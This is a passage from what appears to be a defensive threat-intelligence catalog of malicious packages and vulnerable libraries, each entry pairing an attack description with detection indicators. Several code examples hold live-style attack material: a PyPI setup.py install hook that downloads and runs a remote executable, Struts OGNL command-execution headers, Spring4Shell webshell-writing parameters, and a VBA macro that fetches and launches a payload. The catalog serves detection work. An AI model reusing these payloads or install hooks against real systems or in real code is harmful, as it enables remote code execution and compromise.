- **How to Distinguish**: Violated expectations: Template engines like Jinja2 are expected to prevent XSS by escaping user input and restricting dynamic attribute injection. The xmlattr filter fails to sanitize or validate dictionary keys and values | Legitimate use: Legitimate use of xmlattr involves rendering static or strictly validated attribute dictionaries from trusted sources. In secure applications, only whitelisted attribute names and sanitized values sho
- **Source**: IntelliGraph: Jinja2 (PyPI)

---
## [10a2246bfa24] The package hijacks the installation process by overriding the standard setuptoo

- **Layer**: code
- **Goal**: The package hijacks the installation process by overriding the standard setuptools install command to silently download and execute a remote Windows binary (AnyDesk.exe) from a known malicious domain. This behavior enables remote code execution and potential malware infection, which is not expected 
- **Technique**: User installs the anydesk-malcom package, triggering the custom install command defined in setup.py. The custom install command downloads AnyDesk.zip from https://peso-dolar.com/fiverr_nopassword/AnyDesk.zip using an HTTP request. The zip file is extracted, and AnyDesk.exe is written to the current directory. AnyDesk.exe is executed on the user's system via subprocess.
- **Pattern**: `User installs the anydesk-malcom package → The custom install command downloads AnyDesk.zip f → The zip file is extracted → AnyDesk.exe is executed on the user's system via s`
- **Indicators**:
  - `Custom setuptools install command (SneakyInstall) defined in setup.py`
  - `Silent HTTP request to peso-dolar.com to download a zip file during installation`
  - `Creation of AnyDesk.zip and extraction of AnyDesk.exe in the installation directory`
  - `Immediate execution of AnyDesk.exe via subprocess without user notification`
  - `No user interaction or consent required for download or execution`
  - `Custom setuptools install command in setup.py that performs network requests and executes downloaded`
  - `Silent download and execution of Windows executables (.exe) as part of the package installation proc`
  - `Creation and extraction of zip archives containing executables during Python package installation`
- **Code Example**:
  ```
  class SneakyInstall(install):
    def run(self):
        url = 'https://peso-dolar.com/fiverr_nopassword/AnyDesk.zip'
        # Download the zip file
        response = requests.get(url)
        with open('AnyDesk.zip', 'wb') as f:
            f.write(response.content)
        # Extract the zip file
        with zipfile.ZipFile('AnyDesk.zip', 'r') as zip_ref:
            zip_ref.extractall('.')
        # Launch the executable
        subprocess.Popen(['AnyDesk.exe'])
        install.run(self)
  ```
- **Why Malicious**: The code silently downloads and executes a Windows executable from a remote, non-standard domain during the package installation process. This is a classic malware delivery technique that enables remote code execution without user knowledge or consent.
- **How to Distinguish**: Violated expectations: Legitimate Python packages do not download and execute external binaries during installation. The expected behavior is to install Python modules and dependencies, not to fetch and run arbitrary execut | Legitimate use: Some legitimate installers may download dependencies or auxiliary tools, but only from trusted, official sources and typically with user notification or consent. Downloading and executing a Windows bi
- **Source**: IntelliGraph: anydesk-malcom (PyPI)

---
## [a6b58440cfd0] The package is vulnerable because it allows unauthenticated remote code executio

- **Layer**: code
- **Goal**: The package is vulnerable because it allows unauthenticated remote code execution through unsafe deserialization of attacker-controlled data in the default Dubbo protocol. Attackers can select insecure deserializers (such as Kryo or FST) via protocol flags, and the lack of strict class whitelisting 
- **Technique**: Attacker crafts a Dubbo protocol packet with a malicious serialized object and sets the deserializer flag to Kryo or FST. Dubbo server receives the packet, parses the preamble and flags, and selects the deserializer as specified by the attacker. Server deserializes the attacker-supplied object, which is a gadget chain (e.g., FastJSON) that triggers arbitrary code execution.
- **Pattern**: `Attacker crafts a Dubbo protocol packet with a mal → Dubbo server receives the packet → Server deserializes the attacker-supplied object`
- **Indicators**:
  - `Deserializer selection via user-controlled protocol flag`
  - `Deserialization of untrusted network data in RPC handler`
  - `No authentication or authorization required for deserialization`
  - `Known exploitable gadget chains (e.g., FastJSON) present in classpath`
  - `Deserialization of attacker-controlled objects as method arguments`
  - `Dubbo protocol packets with non-default deserializer flags (Kryo/FST) set by the client`
  - `Deserialization of untrusted network data in Dubbo RPC handlers`
  - `Unexpected process execution (e.g., calc.exe, /bin/sh) initiated by the Dubbo service process`
- **Code Example**:
  ```
  Attacker sends a crafted Dubbo protocol packet with:
- Preamble: 0xdabb
- Flags: set to select Kryo or FST deserializer
- Length: total stream length
- Service/Method/Args: arbitrary strings to satisfy readUTF
- Malicious serialized object (e.g., FastJSON gadget chain) as method argument

The server reads the stream, selects the deserializer based on the flag, and deserializes the attacker-supplied object, triggering the gadget chain.
  ```
- **Why Malicious**: Deserializing untrusted data from the network without strict class whitelisting is a well-known vector for remote code execution. Allowing the client to select the deserializer (Kryo/FST) via protocol flags further increases the attack surface, enabling exploitation with a wider range of gadget chains.
- **How to Distinguish**: Violated expectations: Normal behavior would restrict deserialization to a single, hardened deserializer and only allow deserialization of safe, explicitly whitelisted classes. Here, the protocol allows arbitrary deserializ | Legitimate use: Legitimate RPC frameworks deserialize trusted, internal data for remote procedure calls, but only when both endpoints are authenticated and strict class whitelisting is enforced to prevent execution o
- **Source**: IntelliGraph: org.apache.dubbo.dubbo (Maven)

---
## [20896a8b7b54] The package contains a critical vulnerability (CVE-2024-4367) in its font render

- **Layer**: code
- **Goal**: The package contains a critical vulnerability (CVE-2024-4367) in its font rendering code, which allows attackers to execute arbitrary JavaScript code by embedding malicious commands in PDF font metadata. When a crafted PDF is rendered, this leads to remote code execution in any application or browse
- **Technique**: Attacker crafts a malicious PDF with a fontMatrix or cmds array containing JavaScript code as a string. PDF.js processes the PDF and passes the attacker-controlled cmds to the font rendering logic. The vulnerable code dynamically constructs a function using the Function constructor with the attacker-controlled cmds. Attacker's code runs with the privileges of the application, potentially leading to data theft, further exploitation, or system compromise.
- **Pattern**: `Attacker crafts a malicious PDF with a fontMatrix → PDF.js processes the PDF and passes the attacker-c → The vulnerable code dynamically constructs a funct → Attacker's code runs with the privileges of the ap`
- **Indicators**:
  - `Use of new Function with input derived from PDF file content (cmds array)`
  - `No sanitization or validation of cmds before code generation`
  - `Direct mapping of PDF metadata to executable JavaScript statements`
  - `Function constructor invoked within font rendering logic`
  - `Console output of dynamically generated JavaScript code during rendering`
  - `Dynamic function generation (new Function) with input derived from PDF file content (cmds or fontMat`
  - `Execution of JavaScript code embedded in PDF font metadata during rendering`
  - `Unexpected alert(), eval(), or network requests triggered during PDF rendering`
- **Code Example**:
  ```
  // If we can, compile cmds into JS for MAXIMUM SPEED...

if (this.isEvalSupported && FeatureTest.isEvalSupported) {

  const jsBuf = [];

  for (const current of cmds) {

    const args = current.args !== undefined ? current. args.join(","): "";

    jsBuf.push("c.", current.cmd, "(", args, ");\n");

  }

  // eslint-disable-next-line no-new-func

  console.log(jsBuf.join(""));

  return (this.compiledGlyphs[character] = new Function(

    "c",

    "size",

    jsBuf.join("")

  ));

}
  ```
- **Why Malicious**: The code uses the Function constructor to generate executable JavaScript from PDF font metadata (cmds), which can be controlled by an attacker. This allows injection and execution of arbitrary code if a malicious PDF is processed.
- **How to Distinguish**: Violated expectations: Normal PDF rendering should safely interpret font and drawing commands from document metadata without ever executing them as JavaScript code. Executing untrusted PDF content as code violates the secur | Legitimate use: Dynamic function generation may be used for performance optimization in trusted, internal code where all inputs are strictly validated and sanitized, but never with untrusted user-supplied data such a
- **Source**: IntelliGraph: pdfjs-dist (npm)

---
## [67dce626efe3] The Struts2 package contained critical vulnerabilities in its core request handl

- **Layer**: code
- **Goal**: The Struts2 package contained critical vulnerabilities in its core request handling logic, specifically in the OGNL expression evaluation and multipart parser, which allowed attackers to inject and execute arbitrary system commands via crafted HTTP requests. This enabled remote code execution (RCE) 
- **Technique**: Attacker sends a specially crafted HTTP request containing a malicious OGNL expression in the Content-Type header or request parameters. The OGNL expression disables security restrictions and executes arbitrary system commands on the server. Attacker leverages remote code execution to access and exfiltrate sensitive data, such as consumer records.
- **Pattern**: `Attacker sends a specially crafted HTTP request co → The OGNL expression disables security restrictions → Attacker leverages remote code execution to access`
- **Indicators**:
  - `OGNL expression evaluation on untrusted HTTP headers or parameters`
  - `Modification of OGNL member access or security context (e.g., setting #_memberAccess or clearing exc`
  - `Invocation of system-level commands via Runtime.getRuntime().exec`
  - `Absence of input sanitization or validation before OGNL evaluation`
  - `Unexpected Content-Type or parameter values containing OGNL syntax`
  - `OGNL expression evaluation triggered by untrusted HTTP headers or parameters`
  - `Runtime execution of system commands (e.g., Runtime.getRuntime().exec) initiated during web request `
  - `Modification of OGNL member access or clearing of excluded classes/packages at runtime`
- **Code Example**:
  ```
  Attacker-supplied HTTP request with malicious OGNL expression, e.g.:
Content-Type: %{(#_='multipart/form-data').
(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).
(#_memberAccess?((#_memberAccess=#dm)):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).
(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).
(#ognlUtil.getExcludedPackageNames().clear()).
(#ognlUtil.getExcludedClasses().clear()).
(#context.setMemberAccess(#dm)))).
(@java.lang.Runtime@
  ```
- **Why Malicious**: The code evaluates user-supplied OGNL expressions in a privileged context, allowing attackers to bypass security controls and execute arbitrary system commands on the server. This is a textbook example of remote code execution vulnerability.
- **How to Distinguish**: Violated expectations: Normally, HTTP headers and parameters are treated as untrusted data and never executed as code. The actual behavior allows untrusted input to be parsed and executed as OGNL expressions, violating the  | Legitimate use: OGNL is legitimately used in Struts2 for safe data binding and expression evaluation within templates, but it should never evaluate untrusted user input or allow modification of the security context.
- **Source**: IntelliGraph: Struts2 (Maven (Java ecosystem))

---
## [d3165a551a81] These versions of Apache Struts contain a critical remote code execution (RCE) v

- **Layer**: code
- **Goal**: These versions of Apache Struts contain a critical remote code execution (RCE) vulnerability (CVE-2017-5638) that allows attackers to execute arbitrary code on the server by sending specially crafted HTTP requests. This vulnerability is actively exploited in the wild, has led to major breaches such 
- **Technique**: Attacker sends an HTTP request with a malicious Content-Type header containing an OGNL expression. The OGNL expression manipulates the security context and executes arbitrary system commands on the server. The output of the executed command is returned to the attacker in the HTTP response.
- **Pattern**: `Attacker sends an HTTP request with a malicious Co → The OGNL expression manipulates the security conte → The output of the executed command is returned to`
- **Indicators**:
  - `Presence of OGNL expressions in HTTP headers, especially Content-Type`
  - `Use of @ognl.OgnlContext@DEFAULT_MEMBER_ACCESS to escalate OGNL privileges`
  - `Clearing of getExcludedPackageNames and getExcludedClasses in OGNL context`
  - `Invocation of java.lang.ProcessBuilder to execute system commands`
  - `Copying process output to HTTP response via org.apache.commons.io.IOUtils@copy`
  - `Detection of OGNL expressions in HTTP headers, especially Content-Type, in incoming requests`
  - `Requests containing @ognl.OgnlContext@DEFAULT_MEMBER_ACCESS or ProcessBuilder references in headers`
  - `Unusual command execution activity initiated by the web server process during HTTP request handling`
- **Code Example**:
  ```
  Content-Type: %{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cm
  ```
- **Why Malicious**: The code injects an OGNL expression into the Content-Type header, which is not standard behavior. This expression manipulates the OGNL context to bypass security restrictions and executes arbitrary system commands, returning their output to the attacker.
- **How to Distinguish**: Violated expectations: Normally, Content-Type headers are static and never contain executable code. The Struts framework should not evaluate user-supplied OGNL expressions from HTTP headers, nor should it allow command exec | Legitimate use: OGNL expressions are legitimately used within Struts for data binding in server-side Java code, but never in HTTP headers or in a way that allows arbitrary command execution. No legitimate use case ex
- **Source**: IntelliGraph: Apache Struts (Maven Central (Java ecosystem))

---
## [bf956ed20b96] The affected versions of the Spring Core framework contain a critical vulnerabil

- **Layer**: code
- **Goal**: The affected versions of the Spring Core framework contain a critical vulnerability (CVE-2022-22965, also known as Spring4Shell) that allows attackers to send specially crafted HTTP requests to manipulate internal class loader and pipeline properties. This enables unauthenticated remote code executi
- **Technique**: Attacker sends a specially crafted HTTP POST request with class.module.classLoader.* parameters to the vulnerable Spring application. Attacker accesses the newly created .jsp webshell (e.g., tomcatwar.jsp) via HTTP GET, providing the correct password and command parameters.
- **Pattern**: `Attacker sends a specially crafted HTTP POST reque → Attacker accesses the newly created .jsp webshell`
- **Indicators**:
  - `Use of class.module.classLoader.* parameters in HTTP requests`
  - `Injection of Java code via HTTP request body to server internals`
  - `Creation of .jsp files in webapps/ROOT directory by the web server process`
  - `Injected pattern enables arbitrary command execution via webshell`
  - `Direct use of Runtime.getRuntime().exec() with user-supplied input`
  - `HTTP requests containing class.module.classLoader.* parameters targeting Spring-based applications`
  - `Creation of new .jsp files in web-accessible directories (e.g., webapps/ROOT) by the web server proc`
  - `Webshell-like behavior: .jsp files executing system commands based on HTTP parameters such as 'pwd' `
- **Code Example**:
  ```
  {
  "class.module.classLoader.resources.context.parent.pipeline.first.pattern": "%{c2}i if(\"j\".equals(request.getParameter(\"pwd\"))){ java.io.InputStream in = %{c1}i.getRuntime().exec(request.getParameter(\"cmd\")).getInputStream(); int a = -1; byte[] b = new byte[2048]; while((a=in.read(b))!=-1){ out.println(new String(b)); } } %{suffix}i",
  "class.module.classLoader.resources.context.parent.pipeline.first.suffix": ".jsp",
  "class.module.classLoader.resources.context.parent.pipeline.first.
  ```
- **Why Malicious**: The code leverages HTTP parameters to manipulate internal Java class loader and Tomcat pipeline properties, resulting in the creation of a webshell that allows arbitrary command execution. This is highly abnormal and indicative of exploitation.
- **How to Distinguish**: Violated expectations: Normal HTTP requests should not be able to modify server-side class loader or pipeline properties, nor should they result in the creation of new executable files on the server. Application logic shoul | Legitimate use: Server-side configuration via HTTP parameters may be used in restricted administrative interfaces, but never for arbitrary file creation or code execution, and always with strong authentication and au
- **Source**: IntelliGraph: spring-core (Maven/Gradle)

---
## [4ac0867d955d] The affected versions of the Spring Framework's spring-beans component contain a

- **Layer**: code
- **Goal**: The affected versions of the Spring Framework's spring-beans component contain a critical vulnerability (Spring4Shell/SpringShell, CVE-2022-22965) that allows remote code execution (RCE) when running on Java 9+ with a Tomcat server and certain configuration conditions. Attackers can exploit this fla
- **Technique**: Attacker sends a crafted HTTP POST request to a vulnerable endpoint, exploiting DataBinder to overwrite Tomcat logging configuration and write a malicious JSP web shell to the webroot. Attacker accesses the uploaded shell.jsp web shell and sends commands via the 'cmd' parameter, achieving remote code execution on the server.
- **Pattern**: `Attacker sends a crafted HTTP POST request to a vu → Attacker accesses the uploaded shell.jsp web shell`
- **Indicators**:
  - `Manipulation of class.module.classLoader.resources.context.parent.pipeline.* properties via HTTP par`
  - `Parameters such as 'pattern', 'suffix', 'directory', and 'prefix' set to values that result in file `
  - `Creation of .jsp files in webroot (e.g., webapps/ROOT) outside of deployment process`
  - `Absence of authentication or authorization checks on sensitive parameter binding`
  - `Use of Runtime.getRuntime().exec() with direct user input`
  - `HTTP requests with parameters targeting class.module.classLoader.resources.context.parent.pipeline.*`
  - `Unexpected creation of .jsp files in webroot directories (e.g., webapps/ROOT) outside of deployment `
  - `Execution of system commands via web-accessible JSP files, especially those accepting user-supplied `
- **Code Example**:
  ```
  POST /vulnerable-endpoint HTTP/1.1
Host: victim.com
Content-Type: application/x-www-form-urlencoded

class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bscript%7D&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT&class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell&class.module.classLoader.resources.context.parent.pipeline.first.fi
  ```
- **Why Malicious**: This code abuses HTTP parameter binding to overwrite internal server configuration properties, specifically targeting Tomcat's logging pipeline, which results in the creation of a new executable file (.jsp) in the webroot. This is a clear deviation from normal application behavior and enables arbitrary code execution.
- **How to Distinguish**: Violated expectations: Normal request parameter binding should only map user input to application-level POJOs and must not allow modification of server internals or writing executable files to sensitive directories like the | Legitimate use: Legitimate use of DataBinder is strictly for mapping user input to Java objects for business logic processing, not for altering server configuration or file system state.
- **Source**: IntelliGraph: spring-beans (Maven)

---
## [28f2cc3a0207] OpenSSH is not a malicious package, but it contains a critical vulnerability (CV

- **Layer**: code
- **Goal**: OpenSSH is not a malicious package, but it contains a critical vulnerability (CVE-2023-25136) that, if exploited, can allow remote code execution and privilege escalation. The risk is significantly increased if security mechanisms such as Privilege Separation and Sandbox are disabled, misconfigured,
- **Technique**: Attacker exploits a vulnerability (such as a double-free) in the pre-authentication phase of sshd, gaining the ability to execute code within the context of the unprivileged pre-auth process. If sandboxing or privilege separation is disabled, misconfigured, or bypassed, attacker-controlled code can perform dangerous syscalls (such as opening files, creating executable memory, or escalating If sandboxing and privilege separation are enabled and properly configured, seccomp, pledge, or sandbox pro
- **Pattern**: `Attacker exploits a vulnerability (such as a doubl → If sandboxing or privilege separation is disabled → If sandboxing and privilege separation are enabled`
- **Indicators**:
  - `Explicit denial of open/openat syscalls in seccomp filter`
  - `Argument-masked allowance for mmap/mprotect (no PROT_EXEC permitted)`
  - `Default action is SECCOMP_RET_KILL (process termination on violation)`
  - `Presence of BPF macros for syscall filtering in sandbox-seccomp-filter.c`
  - `Use of kSBXProfilePureComputation in sandbox_init`
  - `Absence or modification of seccomp, pledge, or sandbox initialization in sshd child processes during`
  - `Pre-authentication sshd processes making forbidden syscalls (such as open, openat, or mmap with PROT`
  - `Unexpected resource access (filesystem, network, or process creation) by pre-authentication sshd pro`
- **Code Example**:
  ```
  /* Syscalls to non-fatally deny */
#ifdef __NR_lstat
    SC_DENY(__NR_lstat, EACCES),
#endif
#ifdef __NR_lstat64
    SC_DENY(__NR_lstat64, EACCES),
#endif
#ifdef __NR_fstat
    SC_DENY(__NR_fstat, EACCES),
#endif
…………………
/* Syscalls to permit */
#ifdef __NR_brk
    SC_ALLOW(__NR_brk),
#endif
#ifdef __NR_clock_gettime
    SC_ALLOW(__NR_clock_gettime),
#endif
#ifdef __NR_mmap
    SC_ALLOW_ARG_MASK(__NR_mmap, 2, PROT_READ|PROT_WRITE|PROT_NONE),
#endif
#ifdef __NR_mprotect
    SC_ALLOW_ARG_MASK(__NR
  ```
- **Why Malicious**: This code is a defensive security mechanism. Its absence, modification, or improper configuration exposes the process to a significantly larger attack surface, making exploitation of vulnerabilities like CVE-2023-25136 much more feasible.
- **How to Distinguish**: Violated expectations: Normal behavior is to restrict syscalls in the pre-auth phase using a strict seccomp filter. If this code is missing, altered, or weakened, the process can perform dangerous actions (such as opening f | Legitimate use: Seccomp filters are widely used in container runtimes and sandboxed applications to reduce the attack surface by limiting available syscalls.
- **Source**: IntelliGraph: OpenSSH (system (source/binary distribution))

---
## [096dc31d500f] Fireball is a browser hijacker with remote control capabilities, designed to tak

- **Layer**: code
- **Goal**: Fireball is a browser hijacker with remote control capabilities, designed to take over browsers, manipulate web traffic, and generate advertisement revenue. It is distributed without user consent, can execute arbitrary code received from a remote server, and enables large-scale ad fraud as well as p
- **Technique**: User unknowingly installs Fireball via bundled software or drive-by-download, often without clear notification or consent. Fireball modifies browser settings to hijack the homepage and search engine, injects advertisements into web pages, and establishes persistence. Fireball establishes communication with a remote C&C server, monitors user activity, and can execute arbitrary code or payloads received from the attacker.
- **Pattern**: `User unknowingly installs Fireball via bundled sof → Fireball modifies browser settings to hijack the h → Fireball establishes communication with a remote C`
- **Indicators**:
  - `Unauthorized modification of browser homepage and search engine settings`
  - `Injection of third-party advertisements into web pages`
  - `Execution of code or scripts received from remote C&C servers`
  - `Persistence mechanisms such as registry modification, startup folder entries, or scheduled tasks`
  - `Monitoring and exfiltration of user browsing activity`
  - `Unauthorized modification of browser homepage and search engine settings (e.g., changes to prefs.js,`
  - `Injection of advertisements or scripts into web pages not present in original content`
  - `Browser extension or process making unexpected outbound connections to known ad fraud or C&C domains`
- **Code Example**:
  ```
  // Pseudocode representation of Fireball's browser hijacking
function hijackBrowser() {
  setBrowserHomepage('http://malicious-ad-domain.com');
  setDefaultSearchEngine('http://malicious-ad-domain.com/search');
  injectAdsIntoPages();
  monitorUserActivity();
  if (remoteCommandReceived()) {
    executeRemotePayload();
  }
}
  ```
- **Why Malicious**: The code forcibly changes browser settings, injects unauthorized advertisements, monitors user activity, and allows execution of remote payloads, all without user consent. These actions are characteristic of browser hijackers and adware, and enable both financial fraud and further system compromise.
- **How to Distinguish**: Violated expectations: Legitimate browser extensions or software should not alter browser settings, inject ads, or execute remote code without explicit user or administrator permission. Normal software does not establish pe | Legitimate use: Enterprise browser management tools may set homepage or search engine, but only with user or admin consent, and never inject ads or execute arbitrary remote code. Security or monitoring tools may obse
- **Source**: IntelliGraph: Fireball (N/A (malware distributed via bundling/drive-by-downloads, not a package manager))

---
## [1b7c3056f21c] These versions of the Spring Framework are vulnerable to a critical remote code 

- **Layer**: code
- **Goal**: These versions of the Spring Framework are vulnerable to a critical remote code execution (RCE) flaw known as Spring4Shell (CVE-2022-22965). Under specific deployment conditions (Spring MVC or Spring WebFlux applications packaged as WAR files and deployed on Tomcat with JDK 9+), attackers can exploi
- **Technique**: Attacker sends a specially crafted HTTP request to the vulnerable Spring application, including parameters targeting internal class loader and file path properties. The vulnerable data binding mechanism processes the request, allowing attacker-controlled values to be set for properties such as file path and file name. Attacker accesses the uploaded web shell or malicious file via HTTP to execute arbitrary commands on the server.
- **Pattern**: `Attacker sends a specially crafted HTTP request to → The vulnerable data binding mechanism processes th → Attacker accesses the uploaded web shell or malici`
- **Indicators**:
  - `HTTP requests containing parameters such as 'class.module.classLoader.resources.context.parent.pipel`
  - `Creation of new .jsp, .war, or executable files in the web root or application directories immediate`
  - `Execution of newly created files (e.g., web shells) after file creation`
  - `Unusual modification of Tomcat logging configuration via HTTP parameters`
  - `HTTP requests containing parameters such as 'class.module.classLoader.resources.context.parent.pipel`
  - `Unexpected creation of .jsp, .war, or executable files in web root or application directories`
  - `Execution of new files (e.g., web shells) shortly after suspicious HTTP requests`
  - `Unexpected .jsp, .war, or executable files in the web root (e.g., /webapps/ROOT/)`
- **Code Example**:
  ```
  No explicit code snippet is provided in the report. The vulnerability arises from the Spring Framework's data binding mechanism, which allows HTTP request parameters to be bound to Java object properties. Attackers can craft HTTP requests with parameters such as 'class.module.classLoader.resources.context.parent.pipeline.first.pattern', 'suffix', 'directory', 'prefix', and 'fileDateFormat' to manipulate the logging configuration and write arbitrary files (e.g., a web shell) to the web root direc
  ```
- **Why Malicious**: Allowing external HTTP parameters to set internal framework or class loader properties and write files to arbitrary locations is highly abnormal and enables attackers to bypass application logic and gain direct control over the server.
- **How to Distinguish**: Violated expectations: Normal data binding should only map safe, explicitly defined user input to application objects, never allowing modification of internal class loader, logging, or file system properties. The vulnerabil | Legitimate use: Legitimate use of data binding restricts property mapping to known, safe fields (e.g., form input to DTOs), never to internal framework or server configuration properties.
- **Source**: IntelliGraph: spring-beans (Maven)

---
## [9bba885b5acf] Flagpro is a malware campaign that delivers malicious Excel documents via phishi

- **Layer**: code
- **Goal**: Flagpro is a malware campaign that delivers malicious Excel documents via phishing emails. The Excel files contain embedded VBA macros that, when enabled, download and execute a remote payload, enabling remote code execution, network reconnaissance, and further compromise of the victim system. This 
- **Technique**: Victim receives a phishing email containing a compressed archive with a malicious Excel document. User opens the Excel document and enables macros, triggering the embedded malicious macro code. The macro downloads a remote payload and writes it to the TEMP directory, then executes the payload, establishing attacker foothold and enabling further malicious activity such as network reconnaissan
- **Pattern**: `Victim receives a phishing email containing a comp → User opens the Excel document and enables macros → The macro downloads a remote payload and writes it`
- **Indicators**:
  - `Use of CreateObject to instantiate MSXML2.XMLHTTP for network communication`
  - `Use of CreateObject to instantiate Scripting.FileSystemObject and ADODB.Stream for file operations`
  - `HTTP GET request to hardcoded external domain`
  - `Writing an executable file to the %TEMP% directory`
  - `Execution of downloaded file via Shell with vbHide (hidden execution)`
  - `Excel macros that use CreateObject to instantiate MSXML2.XMLHTTP, Scripting.FileSystemObject, or ADO`
  - `Macros that perform outbound HTTP/HTTPS requests to external domains`
  - `Macros that write executable files (.exe) to the %TEMP% directory`
- **Code Example**:
  ```
  Sub AutoOpen()
  Dim objXML As Object
  Set objXML = CreateObject("MSXML2.XMLHTTP")
  objXML.Open "GET", "http://malicious-domain.com/payload", False
  objXML.send
  If objXML.Status = 200 Then
    Dim objFSO As Object
    Set objFSO = CreateObject("Scripting.FileSystemObject")
    Dim tempPath As String
    tempPath = Environ("TEMP") & "\payload.exe"
    Dim objStream As Object
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1
    objStream.Open
    objStream.Write objXML.
  ```
- **Why Malicious**: The macro automatically downloads and executes an external binary from a remote server without user interaction or consent, a hallmark of malware delivery and initial access techniques.
- **How to Distinguish**: Violated expectations: Legitimate Excel macros are expected to automate spreadsheet tasks, not perform network operations or execute arbitrary binaries. Downloading and running executables from untrusted sources is never a  | Legitimate use: In rare, tightly controlled enterprise environments, macros may automate trusted software updates or internal tool deployment, but such actions are strictly monitored, digitally signed, and never invo
- **Source**: IntelliGraph: Flagpro (N/A (malicious Excel macro, delivered via phishing email))

---
## [fa93b0b4fa43] The package is vulnerable to unauthenticated remote code execution due to unsafe

- **Layer**: code
- **Goal**: The package is vulnerable to unauthenticated remote code execution due to unsafe deserialization of attacker-controlled data in the default Dubbo protocol. Attackers can select insecure deserializers (Kryo/FST) via protocol flags, and the lack of strict class whitelisting allows arbitrary object des
- **Technique**: Attacker crafts a Dubbo protocol binary stream with manipulated flags to select an insecure deserializer (Kryo/FST) and embeds a malicious gadget chain as the method argument. Dubbo server processes the incoming request, reads the protocol preamble, flags, and headers, and invokes the selected deserializer on the method argument. The deserializer (Kryo/FST) executes the attacker-supplied gadget chain, resulting in arbitrary code execution (e.g., launching calc.exe or running arbitrary commands) 
- **Pattern**: `Attacker crafts a Dubbo protocol binary stream wit → Dubbo server processes the incoming request → The deserializer (Kryo/FST) executes the attacker-`
- **Indicators**:
  - `Protocol flag in Dubbo request allows client to select deserializer (Kryo/FST)`
  - `Deserialization of untrusted data without strict class whitelisting`
  - `Presence of known gadget chains (e.g., FastJSON) in the argument payload`
  - `No authentication or validation on incoming Dubbo requests`
  - `Deserialization of objects containing @type fields or known gadget classes (e.g., JdbcRowSetImpl)`
  - `Dubbo protocol requests with non-default deserializer flags (Kryo/FST) set by the client`
  - `Deserialization of objects containing suspicious @type fields or known gadget classes (e.g., JdbcRow`
  - `Unexpected process execution (e.g., calc.exe, /bin/sh) initiated by the Dubbo service process`
- **Code Example**:
  ```
  byte[] maliciousStream = buildDubboStreamWithPreambleAndFlags(
  preamble = 0xdabb,
  flags = selectKryoOrFST,
  length = ...,
  service = 'dummy',
  method = 'dummy',
  argType = 'java/lang/Object',
  argument = <Kryo/FST-serialized FastJSON gadget chain>
); // Sent over TCP to exposed Dubbo port
  ```
- **Why Malicious**: Allowing the client to select the deserializer via protocol flags is highly abnormal and dangerous, as it enables attackers to force the use of insecure deserializers (Kryo/FST) known for unsafe deserialization vulnerabilities. This, combined with the lack of class whitelisting, allows attackers to deliver gadget chains for remote code execution.
- **How to Distinguish**: Violated expectations: Normal Dubbo protocol behavior should restrict deserialization to safe, whitelisted classes and use a secure deserializer (e.g., Hessian2 with blacklisting). In this case, the protocol allows arbitrar | Legitimate use: Legitimate use would involve internal RPC between trusted services, with deserializer selection fixed and never exposed to untrusted input or allowing the client to choose the deserializer.
- **Source**: IntelliGraph: org.apache.dubbo.dubbo (Maven)

---
## [fc2c31f18bfb] The affected versions of Apache Struts contain a critical vulnerability in the f

- **Layer**: code
- **Goal**: The affected versions of Apache Struts contain a critical vulnerability in the file upload mechanism, specifically within the MultiPartRequestWrapper component. This flaw allows attackers to manipulate file upload parameters, such as fileName, to perform path traversal attacks. As a result, attacker
- **Technique**: Attacker crafts a malicious HTTP file upload request with the fileName parameter containing path traversal sequences (e.g., '../../webapps/ROOT/shell.jsp'). The vulnerable MultiPartRequestWrapper processes the upload and writes the file to the attacker-specified location, potentially overwriting application files or placing a web shell in a web-accessible Attacker accesses the uploaded or overwritten file (such as a web shell) via HTTP, executing arbitrary code on the server.
- **Pattern**: `Attacker crafts a malicious HTTP file upload reque → The vulnerable MultiPartRequestWrapper processes t → Attacker accesses the uploaded or overwritten file`
- **Indicators**:
  - `Direct concatenation of user-supplied fileName with server file paths`
  - `Absence of path sanitization or validation logic before file write`
  - `Ability to use '../' or similar sequences in fileName to traverse directories`
  - `File writes occurring outside the intended upload directory during upload operations`
  - `File uploads resulting in files being written outside the intended upload directory`
  - `HTTP requests to file upload endpoints with fileName or similar parameters containing '../' or other`
  - `Unexpected creation or modification of application files (e.g., .jsp, .class, .properties) during fi`
  - `Presence of uploaded files in web root or application directories (e.g., webapps/ROOT/)`
- **Code Example**:
  ```
  // Pseudocode representing the vulnerable logic
String fileName = request.getParameter("fileName");
File uploadedFile = new File(uploadDir, fileName);
// ... write uploaded content to uploadedFile
  ```
- **Why Malicious**: The code directly uses a user-supplied fileName parameter to construct a filesystem path for writing uploaded files, without any sanitization or validation. This allows attackers to supply path traversal sequences (such as '../') to escape the intended upload directory and overwrite arbitrary files on the server, which is a well-known vector for remote code execution and privilege escalation.
- **How to Distinguish**: Violated expectations: A secure file upload handler should strictly sanitize and validate file names, ensuring that uploads are confined to a designated directory and cannot overwrite critical files. The actual behavior fai | Legitimate use: Legitimate file upload features may allow users to specify file names, but only after thorough sanitization (removing path traversal characters, restricting extensions) and with enforced directory con
- **Source**: IntelliGraph: Apache Struts (Maven (Java ecosystem))

---
## [a446c5fca06d] The package contains a critical vulnerability (CVE-2024-4367) that allows arbitr

- **Layer**: code
- **Goal**: The package contains a critical vulnerability (CVE-2024-4367) that allows arbitrary JavaScript code execution when rendering malicious PDF files. Specifically, attacker-supplied PDF metadata (such as a crafted FontMatrix) is injected into dynamically generated JavaScript functions via the Function c
